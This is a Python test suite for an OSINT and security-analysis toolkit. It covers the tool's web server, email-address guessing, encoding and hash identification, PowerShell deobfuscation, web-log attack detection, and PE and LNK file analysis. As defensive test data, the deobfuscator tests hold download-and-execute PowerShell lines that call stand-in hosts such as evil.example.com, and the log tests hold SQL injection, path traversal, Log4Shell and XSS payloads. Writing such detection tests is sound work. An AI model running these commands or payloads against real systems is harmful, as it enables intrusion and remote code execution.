            self.assertEqual(codes, [200] * 5 + [429] * 2)
            st, h, body = self.req(base + "/api/meta")             # an API refusal is JSON, so the page can show the reason
            self.assertEqual((st, json.loads(body)), (429, {"error": "Too many requests; wait a minute."}))
            self.assertIn("application/json", h.get("Content-Type"))
            self.assertEqual(h.get("Retry-After"), "60")
        page = dork.web_route("/")[2].decode()
        self.assertIn("async function jsonOf(r", page)               # …and reads a plain-text refusal as the message, too
        self.assertIn("&& !waitLong(r)", page)                       # no automatic retry when told to wait a minute

    def test_proxy_headers_only_when_trusted(self):
        import threading
        with mock.patch.object(dork, "AUTH_MAX_FAILURES", 2):
            for trust, expect in ((True, 200), (False, 429)):
                srv = dork.make_server("127.0.0.1", 0, password="p", quiet=True, trust_proxy=trust)
                threading.Thread(target=srv.serve_forever, daemon=True).start()
                self.addCleanup(lambda s=srv: (s.shutdown(), s.server_close()))
                base = "http://127.0.0.1:%d" % srv.server_address[1]
                bad = {"Authorization": "Basic eDp4", "X-Forwarded-For": "203.0.113.9"}
                for _ in range(2): self.req(base + "/", headers=bad)
                # another client behind the proxy is not locked out — but only if the proxy is trusted
                st = self.req(base + "/", headers={"X-Forwarded-For": "198.51.100.7", "Authorization": "Basic eDpw"})[0]
                self.assertEqual(st, expect, trust)
                _, h, _ = self.req(base + "/healthz", headers={"X-Forwarded-Proto": "https"})
                self.assertEqual("Strict-Transport-Security" in h, trust)        # HSTS only via a trusted HTTPS proxy

    def test_methods(self):
        base = self.start()
        st, h, body = self.req(base + "/", "HEAD")
        self.assertEqual((st, body), (200, b""))
        st, h, _ = self.req(base + "/", "POST")
        self.assertEqual(st, 405)
        self.assertEqual(h["Allow"], "GET, HEAD")

    def test_internal_error_is_contained(self):
        base = self.start()
        with mock.patch("dork.all_dorks", side_effect=RuntimeError("x")):
            st, _, body = self.req(base + "/api/dorks")
        self.assertEqual(st, 500)
        self.assertIn("RuntimeError", json.loads(body)["error"])
        self.assertEqual(self.req(base + "/healthz")[0], 200)  # still alive

    def test_password(self):
        import base64
        base = self.start(password="titok-é")
        st, h, _ = self.req(base + "/")
        self.assertEqual(st, 401)
        self.assertIn("Basic", h["WWW-Authenticate"])
        auth = lambda s: {"Authorization": "Basic " + base64.b64encode(s.encode("utf-8")).decode()}
        self.assertEqual(self.req(base + "/", headers=auth("bárki:titok-é"))[0], 200)
        self.assertEqual(self.req(base + "/", headers=auth("x:rossz"))[0], 401)
        self.assertEqual(self.req(base + "/", headers=auth("titok-é"))[0], 401)   # no colon
        self.assertEqual(self.req(base + "/", headers={"Authorization": "Basic !!!"})[0], 401)
        self.assertEqual(self.req(base + "/", headers={"Authorization": "Bearer x"})[0], 401)
        self.assertEqual(self.req(base + "/healthz")[0], 200)          # health check stays open
        self.assertEqual(self.req(base + "/api/dorks")[0], 401)

    def test_serve_cli_errors(self):
        self.assertEqual(run(["--serve", "--port", "99999"]).returncode, 1)
        self.assertEqual(run(["--serve", "--port", "abc"]).returncode, 1)
        self.assertEqual(run(["--serve", "extra"]).returncode, 1)
        self.assertEqual(run(["--list", "--port", "80"]).returncode, 1)
        self.assertEqual(run(["--serve", "--port"]).returncode, 1)

    def test_serve_port_in_use(self):
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0)); s.listen(1)
        self.addCleanup(s.close)
        r = run(["--serve", "--port", str(s.getsockname()[1])])
        self.assertEqual(r.returncode, 1)
        self.assertIn("did not start", r.stdout.decode("utf-8"))

    def test_serve_process(self):
        """Start the real CLI server process, fetch a page, stop it."""
        import socket, time, urllib.request
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0)); port = s.getsockname()[1]
        p = subprocess.Popen([sys.executable, SCRIPT, "--serve", "--port", str(port)],
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=ENV)
        try:
            body = None
            for _ in range(100):
                try:
                    with urllib.request.urlopen(f"http://127.0.0.1:{port}/healthz", timeout=2) as r:
                        body = r.read(); break
                except OSError:
                    time.sleep(0.1)
            self.assertEqual(body, b"ok")
        finally:
            p.terminate()
            p.communicate(timeout=10)


class TestKnowledgeBaseAndPWA(unittest.TestCase):
    def test_sections_cover_all_reference_data(self):
        secs = {x["id"]: x for x in dork.reference_sections()}
        self.assertEqual(len(secs), 18)
        expect = {"usecases": len(dork.USECASES), "workflow": len(dork.WORKFLOW),
                  "methodology": len(dork.METHODOLOGY), "tools": len(dork.OSINT_TOOLS),
                  "mitre": len(dork.MITRE_RECON), "framework": len(dork.OSINT_FRAMEWORK),
                  "recs": len(dork.PAPER_RECS), "metadata": len(dork.METADATA_TOOLS),
                  "practical": len(dork.PRACTICAL_STEPS), "book": 1 + len(dork.BOOK_CHAPTERS),
                  "legal": len(dork.LEGAL_APAC) + len(dork.LEGAL_INTL),
                  "weblayers": len(dork.WEB_LAYERS) + len(dork.TOR_SEARCH_ENGINES)}
        for k, n in expect.items():
            self.assertEqual(len(secs[k]["items"]), n, k)
        for sec in secs.values():
            self.assertTrue(sec["title"] and sec["source"])
            for i in sec["items"]:
                self.assertEqual(set(i), {"title", "text", "url"})
                self.assertTrue(i["title"] or i["text"])
                if i["url"]:
                    self.assertRegex(i["url"], r"^https?://")

    def test_reference_search(self):
        get = lambda q: json.loads(dork.web_route("/api/reference?q=" + q)[2])["sections"]
        self.assertEqual(len(get("")), 18)
        mitre = get("MITRE")                      # section title match -> whole section
        self.assertEqual(len(mitre), 1)
        self.assertEqual(len(mitre[0]["items"]), len(dork.MITRE_RECON))
        hosts = {urllib.parse.urlsplit(i["url"] or "").hostname for s in get("shodan") for i in s["items"]}
        self.assertIn("www.shodan.io", hosts)
        self.assertEqual(get("zzzznincs"), [])

    def test_png_icons(self):
        import struct, zlib
        for path, size in (("/icon-192.png", 192), ("/icon-512.png", 512),
                           ("/apple-touch-icon.png", 180), ("/favicon.ico", 192)):
            with self.subTest(path=path):
                st, ctype, png, _ = dork.web_route(path)
                self.assertEqual((st, ctype), (200, "image/png"))
                self.assertEqual(png[:8], b"\x89PNG\r\n\x1a\n")
                w, h = struct.unpack(">II", png[16:24])
                self.assertEqual((w, h), (size, size))
                # walk the chunks and verify every CRC and the pixel data size
                pos, idat = 8, b""
                while pos < len(png):
                    n, = struct.unpack(">I", png[pos:pos + 4])
                    tag, data = png[pos + 4:pos + 8], png[pos + 8:pos + 8 + n]
                    crc, = struct.unpack(">I", png[pos + 8 + n:pos + 12 + n])
                    self.assertEqual(crc, zlib.crc32(tag + data) & 0xFFFFFFFF)
                    if tag == b"IDAT": idat += data
                    pos += 12 + n
                self.assertEqual(tag, b"IEND")
                self.assertEqual(len(zlib.decompress(idat)), size * (1 + 3 * size))

    def test_manifest_and_sw(self):
        st, ctype, body, _ = dork.web_route("/manifest.webmanifest")
        m = json.loads(body)
        self.assertEqual((st, m["display"], m["start_url"]), (200, "standalone", "/"))
        for icon in m["icons"]:
            self.assertEqual(dork.web_route(icon["src"])[0], 200)
        st, ctype, body, extra = dork.web_route("/sw.js")
        self.assertEqual(st, 200)
        self.assertIn("javascript", ctype)
        self.assertIn("osint-vault-" + dork.BUILD, body.decode())     # cache name follows every page change
        csp = dork._CSP
        self.assertIn("manifest-src 'self'", csp)
        self.assertIn("worker-src 'self'", csp)
        html = dork.web_route("/")[2].decode()
        self.assertIn('rel="manifest"', html)
        self.assertIn('data-tab="ref"', html)


class TestEmailsAndCodec(unittest.TestCase):
    def test_slug(self):
        self.assertEqual(dork.ascii_slug("Kovács-Nagy Őrs Ügyes"), "kovacsnagyorsugyes")
        self.assertEqual(dork.ascii_slug("  ...  "), "")

    def test_email_candidates(self):
        e = dork.email_candidates("Péter Kovács", "acme.hu")
        self.assertEqual(e[:4], ["peter.kovacs@acme.hu", "peterkovacs@acme.hu",
                                 "p.kovacs@acme.hu", "pkovacs@acme.hu"])
        self.assertEqual(len(e), len(set(e)))
        self.assertTrue(all(re.fullmatch(r"[a-z0-9._-]+@acme\.hu", x) for x in e))
        self.assertEqual(dork.email_candidates("Áron", "acme.hu"), ["aron@acme.hu"])
        self.assertEqual(dork.email_candidates("  ", "acme.hu"), [])
        # middle names: first + last word are used
        self.assertEqual(dork.email_candidates("Anna Mária Szabó", "x.hu")[0], "anna.szabo@x.hu")
        # one-letter names must not produce duplicates
        e = dork.email_candidates("A B", "x.hu")
        self.assertEqual(len(e), len(set(e)))

    def test_email_dorks(self):
        rows = dork.email_dorks("Péter Kovács", "acme.hu")
        self.assertEqual(rows[0][0], '"Péter Kovács" "@acme.hu"')
        self.assertEqual(len(rows), 5)
        self.assertEqual(len(dork.email_dorks("", "acme.hu")), 4)
        for d, _ in rows:
            self.assertEqual(d.count('"') % 2, 0)

    def dec(self, text):
        return dict(dork.decode_all(text))

    def test_decode(self):
        self.assertEqual(self.dec("aGVsbG8gdmlsw6Fn"), {"Base64": "hello világ"})
        self.assertEqual(self.dec("aGVsbG8_"), {"Base64url": "hello?"})
        self.assertEqual(self.dec("hello%20vil%C3%A1g")["URL"], "hello világ")
        self.assertEqual(self.dec("0x68:65:6c:6c:6f")["Hex"], "hello")
        self.assertEqual(self.dec("01101000 01101001")["Binary"], "hi")
        self.assertEqual(self.dec("&lt;b&gt; &amp;")["HTML entity"], "<b> &")
        self.assertEqual(self.dec("uryyb"), {"ROT13": "hello"})
        jwt = self.dec("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.sig")["JWT"]
        self.assertIn('"alg": "HS256"', jwt)
        self.assertIn('"sub": "123"', jwt)
        # no false positives
        self.assertEqual(self.dec(""), {})
        self.assertEqual(self.dec("§§§"), {})
        self.assertNotIn("Hex", self.dec("deadbeef"))            # not readable text
        self.assertEqual(self.dec("5d41402abc4b2a76b9719d911017c592"), {})  # a hash: no ROT13 noise
        self.assertNotIn("JWT", self.dec("a.b.c"))

    def test_encode_roundtrip(self):
        for text in ("Hé! árvíztűrő tükörfúrógép", "a&b <c> \"d\"", "x"):
            enc = dict(dork.encode_all(text))
            self.assertEqual(len(enc), 7)
            for method in ("Base64", "Base64url", "URL", "Hex", "Binary", "HTML entity"):
                with self.subTest(text=text, method=method):
                    back = dict(dork.decode_all(enc[method]))
                    if enc[method] == text:      # e.g. HTML escaping of plain text is a no-op
                        continue
                    self.assertIn(text, back.values(), (method, enc[method], back))
        self.assertEqual(dork.encode_all(""), [])

    def test_identify_hash(self):
        import hashlib
        h = lambda name: getattr(hashlib, name)(b"x").hexdigest()
        self.assertEqual(dork.identify_hash(h("md5")), ["MD5 / NTLM / MD4"])
        self.assertEqual(dork.identify_hash(h("sha1").upper()), ["SHA-1 / RIPEMD-160"])
        self.assertEqual(dork.identify_hash(h("sha256")), ["SHA-256 / SHA3-256 / BLAKE2s"])
        self.assertEqual(dork.identify_hash(h("sha512")), ["SHA-512 / SHA3-512 / BLAKE2b / Whirlpool"])
        self.assertEqual(dork.identify_hash("$2b$12$" + "a" * 53), ["bcrypt"])
        self.assertEqual(dork.identify_hash("$argon2id$v=19$m=65536,t=3,p=4$abc$def"), ["Argon2"])
        self.assertEqual(dork.identify_hash("$6$salt$" + "a" * 86), ["SHA-512 crypt (Linux /etc/shadow)"])
        self.assertEqual(dork.identify_hash("hello"), [])
        self.assertEqual(dork.identify_hash("abc"), [])

    def test_web_routes(self):
        get = lambda p, st=200: (lambda r: (self.assertEqual(r[0], st, r[2][:200]), json.loads(r[2]))[1])(dork.web_route(p))
        d = get("/api/emails?name=P%C3%A9ter+Kov%C3%A1cs&domain=www.acme.hu&engine=bing")
        self.assertEqual(d["domain"], "acme.hu")
        self.assertEqual(d["emails"][0], "peter.kovacs@acme.hu")
        self.assertTrue(d["dorks"][0]["search_url"].startswith("https://www.bing.com/"))
        get("/api/emails?name=&domain=acme.hu", 400)
        get("/api/emails?name=x&domain=rossz", 400)
        d = get("/api/decode?text=5d41402abc4b2a76b9719d911017c592")
        self.assertEqual((d["hash"], d["results"]), (["MD5 / NTLM / MD4"], []))
        d = get("/api/decode?text=aGVsbG8%3D")
        self.assertEqual(d["results"], [{"method": "Base64", "value": "hello"}])
        self.assertEqual(len(get("/api/encode?text=x")["results"]), 7)
        self.assertEqual(get("/api/encode?text=")["results"], [])
        long = get("/api/encode?text=" + "a" * 10000)["results"][0]["value"]
        self.assertLessEqual(len(long), 4000 * 4 // 3 + 4)          # input capped at 4000 chars
        m = get("/api/meta")
        self.assertEqual(set(m["search_urls"]), set(dork.SEARCH_ENGINES))

    def test_cli(self):
        r = run(["--emails", "Péter", "Kovács", "acme.hu"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("peter.kovacs@acme.hu", r.stdout.decode("utf-8"))
        self.assertEqual(run(["--emails", "acme.hu"]).returncode, 1)
        self.assertEqual(run(["--emails", "Péter", "rossz"]).returncode, 1)
        self.assertEqual(run(["--emails", "...", "acme.hu"]).returncode, 1)
        r = run(["--decode", "aGVsbG8gdmlsw6Fn"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("hello világ", r.stdout.decode("utf-8"))
        r = run(["--decode", "5d41402abc4b2a76b9719d911017c592"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("MD5", r.stdout.decode("utf-8"))
        self.assertEqual(run(["--decode", "§§§"]).returncode, 1)
        r = run(["--encode", "Hé!"])
        self.assertEqual(r.returncode, 0)
        self.assertIn("SMOpIQ==", r.stdout.decode("utf-8"))
        self.assertEqual(run(["--decode"]).returncode, 1)
        self.assertEqual(run(["--encode"]).returncode, 1)

    def test_menus(self):
        drive = InteractiveBase.drive
        t = InteractiveBase(); t.drive = drive.__get__(t)
        out, cp, _ = t.drive(dork.action_emails, ["Péter Kovács", "acme.hu", "0"])
        self.assertIn("peter.kovacs@acme.hu", cp.call_args_list[0][0][0])
        out, _, _ = t.drive(dork.action_codec, ["1", "aGVsbG8=", ""])
        self.assertIn("hello", out)
        out, _, _ = t.drive(dork.action_codec, ["2", "x", ""])
        self.assertIn("eA==", out)
        out, _, _ = t.drive(dork.action_codec, ["9", ""])
        self.assertIn("Invalid choice", out)


class TestPowerShellDeobf(unittest.TestCase):
    def test_encoded_command(self):
        import base64
        payload = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/a.ps1')"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode()
        d = dork.deobfuscate_powershell(f"powershell -nop -w hidden -enc {enc}")
        self.assertTrue(d["changed"])
        self.assertIn("evil.example.com", d["decoded"])
        self.assertTrue(any("EncodedCommand" in l["method"] for l in d["layers"]))
        msgs = [f["message"] for f in d["flags"]]
        self.assertTrue(any("IEX" in m for m in msgs))
        self.assertTrue(any("DownloadString" in m for m in msgs))
        self.assertGreaterEqual(d["ioc_total"], 1)

    def test_concat_and_format(self):
        d = dork.deobfuscate_powershell("$a=('{1}{0}' -f 'X','IE'); $b='htt'+'p://1.2.3.4/x'")
        self.assertIn("'IEX'", d["decoded"])
        self.assertIn("http://1.2.3.4/x", d["decoded"])

    def test_char_codes(self):
        d = dork.deobfuscate_powershell("[char]104+[char]116+[char]116+[char]112")
        self.assertIn("http", d["decoded"])

    def test_frombase64_gzip(self):
        import base64, gzip
        inner = "Invoke-Expression (iwr http://10.0.0.9/p)"
        blob = base64.b64encode(gzip.compress(inner.encode())).decode()
        src = (f"$s=[IO.Compression.GzipStream]::new([IO.MemoryStream]"
               f"[Convert]::FromBase64String('{blob}'),[IO.Compression.CompressionMode]::Decompress)")
        d = dork.deobfuscate_powershell(src)
        self.assertIn("iwr http://10.0.0.9/p", d["decoded"])
        self.assertTrue(any("Gzip" in l["method"] for l in d["layers"]))

    def test_clean_noop(self):
        d = dork.deobfuscate_powershell("Get-Process | Sort-Object CPU -Descending | Select-Object -First 5")
        self.assertFalse(d["changed"])
        self.assertEqual(d["layers"], [])
        self.assertFalse(any(f["level"] == "high" for f in d["flags"]))

    def test_route(self):
        import base64, json as _json, urllib.parse
        enc = base64.b64encode("IEX(iwr http://evil.example.com)".encode("utf-16-le")).decode()
        st, ct, body, _ = dork.web_route("/api/psdeobf?text=" + urllib.parse.quote(f"-enc {enc}"))
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertIn("evil.example.com", data["decoded"])
        self.assertTrue(data["changed"])
        self.assertGreaterEqual(data["ioc_total"], 1)


class TestWebLog(unittest.TestCase):
    LOG = ('185.220.101.4 - - [13/Dec/2026:10:00:01 +0000] "GET /index.html HTTP/1.1" 200 1024 "-" "Mozilla/5.0"\n'
           '10.0.0.9 - - [13/Dec/2026:10:00:02 +0000] "GET /app?id=1 UNION SELECT u,p FROM users HTTP/1.1" 200 55 "-" "sqlmap/1.7"\n'
           '45.1.2.3 - - [13/Dec/2026:10:00:03 +0000] "GET /../../etc/passwd HTTP/1.1" 404 0 "-" "curl/8.0"\n'
           '45.1.2.3 - - [13/Dec/2026:10:00:04 +0000] "GET /.env HTTP/1.1" 404 0 "-" "python-requests/2.31"\n'
           '1.2.3.4 - - [13/Dec/2026:10:00:06 +0000] "GET /x?q=${jndi:ldap://evil/a} HTTP/1.1" 500 0 "-" "Mozilla"\n'
           'garbage line that does not parse')

    def test_parse_counts(self):
        d = dork.parse_web_log(self.LOG)
        self.assertEqual(d["parsed"], 5)
        self.assertEqual(d["unparsed"], 1)
        self.assertEqual(d["status_classes"], {"2xx": 2, "3xx": 0, "4xx": 2, "5xx": 1, "other": 0})

    def test_attack_signatures(self):
        types = {f["type"]: f for f in dork.parse_web_log(self.LOG)["findings"]}
        self.assertIn("SQL injection", types)
        self.assertIn("Path traversal / LFI", types)
        self.assertIn("Log4Shell / JNDI", types)
        self.assertIn("Sensitive file probe", types)
        self.assertIn("Scanner / tool user-agent", types)
        self.assertEqual(types["SQL injection"]["level"], "high")
        self.assertEqual(types["SQL injection"]["ips"][0]["value"], "10.0.0.9")

    def test_encoded_attacks_as_real_logs_record_them(self):
        line = '203.0.113.{n} - - [10/Oct/2024:13:55:36 +0000] "GET {p} HTTP/1.1" 200 512 "-" "Mozilla/5.0"'
        cases = {"/item.php?id=1%20UNION%20SELECT%20password%20FROM%20users": "SQL injection",
                 "/item.php?id=1+UNION+ALL+SELECT+NULL,NULL--": "SQL injection",
                 "/item.php?id=1/**/UNION/**/SELECT/**/1": "SQL injection",
                 "/item.php?id=1%27%20AND%20extractvalue(1,concat(0x7e,@@version))--": "SQL injection",
                 "/q?x=1;WAITFOR%20DELAY%20%270:0:5%27--": "SQL injection",
                 "/static/%252e%252e%252f%252e%252e%252fetc%252fpasswd": "Path traversal / LFI",       # encoded twice
                 "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E": "Cross-site scripting (XSS)",
                 "/x?u=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D": "Log4Shell / JNDI"}
        for n, (path, want) in enumerate(cases.items()):
            types = [f["type"] for f in dork.parse_web_log(line.format(n=n, p=path))["findings"]]
            self.assertIn(want, types, path)
        for path in ("/news/european-union-selection-2024", "/blog/selecting-a-union-rep", "/a%2Fb%3Fc%3Dd", "/%ff%fe%00x"):
            self.assertEqual(dork.parse_web_log(line.format(n=1, p=path))["findings"], [], path)
        d = dork.parse_web_log(line.format(n=9, p="/item.php?id=1%20UNION%20SELECT%201"))
        self.assertIn("%20UNION%20SELECT", d["findings"][0]["sample"], "the sample stays as it was logged")

    def test_top_ips(self):
        d = dork.parse_web_log(self.LOG)
        self.assertEqual(d["top_ips"][0]["value"], "45.1.2.3")
        self.assertEqual(d["top_ips"][0]["count"], 2)

    def test_findings_sorted_by_severity(self):
        levels = [f["level"] for f in dork.parse_web_log(self.LOG)["findings"]]
        order = {"high": 0, "medium": 1, "low": 2}
        self.assertEqual(levels, sorted(levels, key=lambda l: order[l]))

    def test_empty_and_clean(self):
        self.assertEqual(dork.parse_web_log("")["parsed"], 0)
        clean = '1.1.1.1 - - [13/Dec/2026:10:00:01 +0000] "GET /home HTTP/1.1" 200 10 "-" "Mozilla/5.0"'
        self.assertEqual(dork.parse_web_log(clean)["findings"], [])

    def test_route(self):
        import json as _json, urllib.parse
        st, ct, body, _ = dork.web_route("/api/weblog?text=" + urllib.parse.quote(self.LOG))
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertEqual(data["parsed"], 5)
        self.assertTrue(any(f["type"] == "SQL injection" for f in data["findings"]))


class TestPE(unittest.TestCase):
    @staticmethod
    def make_pe(pe64=False, dll=False, rwx=False, no_aslr=False):
        import struct
        e_lfanew = 0x80
        machine = 0x8664 if pe64 else 0x14c
        magic = 0x20b if pe64 else 0x10b
        opt_size = 0xF0 if pe64 else 0xE0
        sec_rva, sec_raw = 0x1000, 0x200
        off_impdesc, off_ilt, off_iat, off_hint, off_dllname = 0x00, 0x28, 0x30, 0x38, 0x50
        sec = bytearray(0x100)
        thunk_fmt = "<Q" if pe64 else "<I"
        struct.pack_into("<IIIII", sec, off_impdesc,
                         sec_rva + off_ilt, 0, 0, sec_rva + off_dllname, sec_rva + off_iat)
        struct.pack_into(thunk_fmt, sec, off_ilt, sec_rva + off_hint)
        struct.pack_into(thunk_fmt, sec, off_iat, sec_rva + off_hint)
        struct.pack_into("<H", sec, off_hint, 0)
        sec[off_hint + 2:off_hint + 2 + 12] = b"ExitProcess\x00"
        sec[off_dllname:off_dllname + 13] = b"kernel32.dll\x00"
        buf = bytearray(sec_raw + len(sec))
        buf[sec_raw:sec_raw + len(sec)] = sec
        buf[0:2] = b"MZ"
        struct.pack_into("<I", buf, 0x3C, e_lfanew)
        buf[e_lfanew:e_lfanew + 4] = b"PE\x00\x00"
        coff = e_lfanew + 4
        chars = 0x2000 if dll else 0x0002
        struct.pack_into("<HHIIIHH", buf, coff, machine, 1, 0x5F000000, 0, 0, opt_size, chars)
        opt = coff + 20
        struct.pack_into("<H", buf, opt, magic)
        struct.pack_into("<I", buf, opt + 16, sec_rva)
        dllchar = 0x0100 | 0x4000 | (0 if no_aslr else 0x0040)
        if pe64:
            struct.pack_into("<Q", buf, opt + 24, 0x140000000)
            struct.pack_into("<HH", buf, opt + 68, 3, dllchar)
            struct.pack_into("<I", buf, opt + 108, 16)
            dir_off = opt + 112
        else:
            struct.pack_into("<I", buf, opt + 28, 0x400000)
            struct.pack_into("<HH", buf, opt + 68, 3, dllchar)
            struct.pack_into("<I", buf, opt + 92, 16)
            dir_off = opt + 96
        struct.pack_into("<II", buf, dir_off + 8, sec_rva + off_impdesc, 40)
        sh = opt + opt_size
        schars = 0x60000020 | (0x80000000 if rwx else 0)
        struct.pack_into("<8sIIII", buf, sh, b".text\x00\x00\x00", 0x100, sec_rva, 0x100, sec_raw)
        struct.pack_into("<I", buf, sh + 36, schars)
        return bytes(buf)

    @staticmethod
    def make_pe_imports(spec, pe64=False):
        """A PE whose import table holds spec: [(library name, [function name or ordinal number, ...]), ...]."""
        import struct
        sec_rva, sec_raw, size = 0x1000, 0x200, 0x2000
        sec = bytearray(size)
        fmt, flag = ("<Q", 1 << 63) if pe64 else ("<I", 1 << 31)
        pos = [(len(spec) + 1) * 20]

        def put(b, align=2):
            at = -(-pos[0] // align) * align
            sec[at:at + len(b)] = b
            pos[0] = at + len(b)
            return sec_rva + at
        for i, (dll, funcs) in enumerate(spec):
            thunks = [flag | f if isinstance(f, int) else put(b"\0\0" + f.encode("latin-1") + b"\0") for f in funcs] + [0]
            table = b"".join(struct.pack(fmt, x) for x in thunks)
            ilt, iat, name = put(table, 8), put(table, 8), put(dll.encode("latin-1") + b"\0")
            struct.pack_into("<IIIII", sec, i * 20, ilt, 0, 0, name, iat)
        e_lfanew, opt_size = 0x80, (0xF0 if pe64 else 0xE0)
        buf = bytearray(sec_raw) + sec
        buf[0:2] = b"MZ"
        struct.pack_into("<I", buf, 0x3C, e_lfanew)
        buf[e_lfanew:e_lfanew + 4] = b"PE\0\0"
        coff = e_lfanew + 4
        struct.pack_into("<HHIIIHH", buf, coff, 0x8664 if pe64 else 0x14c, 1, 0x5F000000, 0, 0, opt_size, 0x0002)
        opt = coff + 20
        struct.pack_into("<H", buf, opt, 0x20b if pe64 else 0x10b)
        struct.pack_into("<I", buf, opt + 16, sec_rva)
        struct.pack_into("<HH", buf, opt + 68, 3, 0x0140)
        if pe64:
            struct.pack_into("<Q", buf, opt + 24, 0x140000000)
            struct.pack_into("<I", buf, opt + 108, 16)
            dir_off = opt + 112
        else:
            struct.pack_into("<I", buf, opt + 28, 0x400000)
            struct.pack_into("<I", buf, opt + 92, 16)
            dir_off = opt + 96
        struct.pack_into("<II", buf, dir_off + 8, sec_rva, (len(spec) + 1) * 20)
        struct.pack_into("<8sIIII", buf, opt + opt_size, b".idata\0\0", size, sec_rva, size, sec_raw)
        struct.pack_into("<I", buf, opt + opt_size + 36, 0xC0000040)
        return bytes(buf)

    def test_pe32_headers(self):
        d = dork.analyze_pe(self.make_pe())
        self.assertEqual(d["format"], "PE32")
        self.assertEqual(d["machine"], "x86 (32-bit)")
        self.assertEqual(d["type"], "EXE")
        self.assertTrue(d["aslr"] and d["dep_nx"] and d["cfg"])
        self.assertEqual(len(d["sha256"]), 64)

    def test_imphash_and_imports(self):
        d = dork.analyze_pe(self.make_pe())
        self.assertEqual(d["imphash"], "f9ade0aa18f660a34a4fa23392e21838")
        self.assertEqual(d["imports"], [{"dll": "kernel32.dll", "functions": ["ExitProcess"], "count": 1}])
        self.assertEqual(d["import_count"], 1)

    def test_imphash_follows_pefile(self):
        """The imphash VirusTotal shows is pefile's: ordinals from ws2_32 / oleaut32 get their names, only .dll / .ocx /
        .sys is cut from the library name, a long C++ name stays whole, a name no linker writes is *invalid*."""
        import hashlib
        cpp = "?run@Job@@QAEXV?$basic_string@DU?$char_traits@D@std@@V?$allocator@D@2@@std@@V?$vector@HV?$allocator@H@std@@@4@@Z"
        spec = [("WS2_32.dll", [23, 4, 115, 999]), ("KERNEL32.dll", ["ExitProcess", "GetProcAddress"]), ("helper.exe", ["Run"]),
                ("OLEAUT32.dll", [2]), ("msvcp.dll", [cpp + "Q" * 40]), ("odd.dll", ["bad name"]), ("drv.SYS", ["Go"]),
                ("bad<dll>.dll", ["X"])]
        expected = ",".join(["ws2_32.socket", "ws2_32.connect", "ws2_32.wsastartup", "ws2_32.ord999", "kernel32.exitprocess",
                             "kernel32.getprocaddress", "helper.exe.run", "oleaut32.sysallocstring",
                             "msvcp." + (cpp + "Q" * 40).lower(), "odd.*invalid*", "drv.go", "*invalid*.x"])
        for pe64 in (False, True):
            with self.subTest(pe64=pe64):
                d = dork.analyze_pe(self.make_pe_imports(spec, pe64))
                self.assertEqual(d["imphash"], hashlib.md5(expected.encode()).hexdigest())
                ws = next(i for i in d["imports"] if i["dll"] == "WS2_32.dll")
                self.assertEqual(ws["functions"], ["socket (ordinal 23)", "connect (ordinal 4)", "WSAStartup (ordinal 115)", "ord999"])
                self.assertEqual(d["import_count"], 12)
                self.assertIn("*invalid*", [i["dll"] for i in d["imports"]])
                sus = " ".join(f["message"] for f in d["flags"] if "Suspicious imports" in f["message"])
                self.assertIn("connect", sus)          # known only because the ordinal got its name
                self.assertIn("GetProcAddress", sus)

    def test_imphash_agrees_with_the_yara_module(self):
        # two parsers, one answer: the PE analyzer and YARA's pe.imphash() on the same file
        spec = [("WS2_32.dll", [23, 115, 999]), ("KERNEL32.dll", ["ExitProcess"]), ("helper.exe", ["Run"]), ("OLEAUT32.dll", [2])]
        for pe64 in (False, True):
            with self.subTest(pe64=pe64):
                data = self.make_pe_imports(spec, pe64)
                h = dork.analyze_pe(data)["imphash"]
                r = dork.yara_scan('import "pe" rule I { condition: pe.imphash() == "%s" }' % h, data)
                self.assertEqual((r.get("errors"), r["match_count"]), ([], 1), h)

    def test_pe64_dll(self):
        d = dork.analyze_pe(self.make_pe(pe64=True, dll=True))
        self.assertEqual(d["format"], "PE32+")
        self.assertEqual(d["machine"], "x64 (AMD64)")
        self.assertEqual(d["type"], "DLL")
        self.assertTrue(d["is_dll"])

    def test_flags_rwx_and_aslr(self):
        d = dork.analyze_pe(self.make_pe(rwx=True, no_aslr=True))
        msgs = [f["message"] for f in d["flags"]]
        self.assertTrue(any("RWX" in m for m in msgs))
        self.assertTrue(any("ASLR disabled" in m for m in msgs))
        self.assertEqual(d["flags"][0]["level"], "high")   # RWX sorts first

    def test_not_a_pe(self):
        self.assertIn("error", dork.analyze_pe(b"this is plainly not an executable file"))
        self.assertIn("error", dork.analyze_pe(b""))

    def test_truncated_mz(self):
        d = dork.analyze_pe(b"MZ" + b"\x00" * 40)
        self.assertIn("error", d)

    def test_route_post(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/pe", self.make_pe())
        self.assertEqual(st, 200)
        data = _json.loads(body)
        self.assertEqual(data["imphash"], "f9ade0aa18f660a34a4fa23392e21838")

    def test_route_post_empty(self):
        import json as _json
        st, ct, body, _ = dork.web_route_post("/api/pe", b"")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(body))

    def test_route_post_unknown(self):
        st, ct, body, _ = dork.web_route_post("/api/nope", b"x")
        self.assertEqual(st, 404)

    def test_get_route_has_no_pe(self):
        # /api/pe is POST-only; a GET must not resolve to the analyzer
        st, ct, body, _ = dork.web_route("/api/pe")
        self.assertEqual(st, 404)


class TestLnk(unittest.TestCase):
    @staticmethod
    def make_lnk(target=r"C:\Windows\System32\cmd.exe",
                 args="/c powershell -nop -w hidden -enc ZQBjAGgAbwA=",
                 workdir=r"C:\Windows\System32", name="shortcut", unicode=True, machine="DESKTOP-ABC123"):
        import struct, datetime
        CLSID = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
        flags = 0x02 | 0x04 | 0x08 | 0x10 | 0x20 | 0x40 | (0x80 if unicode else 0)
        hdr = bytearray(0x4C)
        struct.pack_into("<I", hdr, 0, 0x4C)
        hdr[4:20] = CLSID
